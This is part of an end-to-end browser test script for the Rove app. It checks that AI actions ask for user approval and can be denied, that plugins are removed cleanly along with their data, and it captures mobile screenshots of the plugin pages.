check("ai", "after a plugin skill, Rove's own actions ask first (bypass mode)", /Leave client 2/.test(step2), step2);
await page.click('.ai-step.approval button:text-is("Deny")');
await sleep(1500);
check("ai", "denied: nothing was left", !(await page.evaluate(() => window.__roveStore().instances.find((i) => i.id === 2)?.ended_at)));
const approved = await page.evaluate(() => JSON.parse(localStorage.getItem("rove:plugins")).find((p) => p.manifest.id === "chat-logger").approvedSkills);
check("ai", "the first-use approval is remembered for that skill", JSON.stringify(approved) === '["search_chat"]', JSON.stringify(approved));

// ---------- remove ----------
await nav("plugins");
await shot("plugins-1440.png");
const seededList = await page.evaluate(() => localStorage.getItem("rove:plugins"));
await page.click('[data-plugin="chat-logger"] button:has-text("remove")');
await page.click('.modal-foot button.danger');
await sleep(800);
check("remove", "removing deletes the plugin and its data", !(await plugin("chat-logger")) && (await page.evaluate(() => localStorage.getItem("rove:plugin-data:chat-logger"))) == null);
check("remove", "its nav tab is gone", (await page.locator('[data-plugin-tab="chat-logger"]').count()) === 0);

const errors = logs.filter((l) => l.startsWith("PAGEERROR"));
check("app", "no uncaught errors in Rove's page", errors.length === 0, errors.join(" | "));
await ctx.close();

// ---------- phone screenshots ----------
if (shots) {
  const m = await context({ width: 390, height: 844 }, true);
  await m.addInitScript((list) => { if (location.href.startsWith(list[0])) localStorage.setItem("rove:plugins", list[1]); }, [ORIGIN, seededList]);
  const p = await m.newPage();
  await p.goto(`${ORIGIN}/`, { waitUntil: "load" });
  await sleep(4500);
  await p.evaluate(() => { const s = document.querySelector(".page-scroll"); const c = document.querySelector(".client"); s.scrollTop = c.getBoundingClientRect().top + s.scrollTop - 90; });
  await sleep(1500);
  await p.screenshot({ path: path.join(shots, "home-390.png") });
  await p.click('.dock button[aria-controls="app-menu"]');
  await sleep(600);
  await p.screenshot({ path: path.join(shots, "menu-390.png") });
  await p.click('.sheet-link:has-text("chat log")');
  await sleep(5000);
  await p.screenshot({ path: path.join(shots, "plugin-page-390.png") });
  await p.evaluate(() => { location.hash = "plugins"; });
  await sleep(1200);
  await p.screenshot({ path: path.join(shots, "plugins-390.png") });
  await p.evaluate(() => { location.hash = "plugin-file=" + btoa(JSON.stringify({ rove_plugin: 1, id: "fps-ping-copy", name: "FPS and ping (copy)", version: "1.0.0", permissions: ["clients", "network", "execute"], card: { kind: "panel", label: "fps", js: "1" } })).replace(/=+$/, ""); });
  await sleep(1200);
  await p.screenshot({ path: path.join(shots, "review-390.png") });
  await p.keyboard.press("Escape");
  await sleep(400);
  await m.close();
}

await browser.close();
const failed = results.filter((r) => !r.pass);
console.log(JSON.stringify({ total: results.length, passed: results.length - failed.length, failed: failed.map((f) => `${f.group}: ${f.name} (${f.detail})`) }, null, 1));
process.exit(failed.length ? 1 : 0);
